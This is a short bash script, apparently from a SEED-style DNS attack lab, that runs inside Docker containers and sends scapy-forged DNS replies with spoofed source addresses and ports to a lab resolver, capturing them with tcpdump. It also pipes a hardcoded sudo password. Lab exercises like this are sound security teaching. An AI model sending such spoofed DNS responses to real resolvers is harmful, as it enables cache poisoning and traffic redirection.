#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
c local-dns-server-10.9.0.53 pkill tcpdump
c seed-attacker pkill -f attack
sleep 1
echo "=== 残留进程（应为空）"
c seed-attacker pgrep -af attack

echo "=== 干净环境下重做端口对照"
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/capD.pcap 'udp and dst port 33333'
sleep 1
printf 'dees\n' | $D python3 -c "
from scapy.all import *
combos = [('172.64.32.162',53),('172.64.32.163',53),('172.64.32.162',5353),('8.8.8.8',53)]
for src,sport in combos:
    p = IP(src=src, dst='10.9.0.53')/UDP(sport=sport, dport=33333, chksum=0)/DNS(
        id=0x4245, qr=1, aa=1, qdcount=1, ancount=1, qd=DNSQR(qname='q.example.com'),
        an=DNSRR(rrname='q.example.com', type='A', ttl=60, rdata='8.8.8.8'))
    send(p, verbose=0)
" 2>&1 | tail -2
sleep 2
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "--- 结果（期望源端口 53/53/5353/53）"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/capD.pcap -nn 2>&1 | head -8
echo "=== DONE"
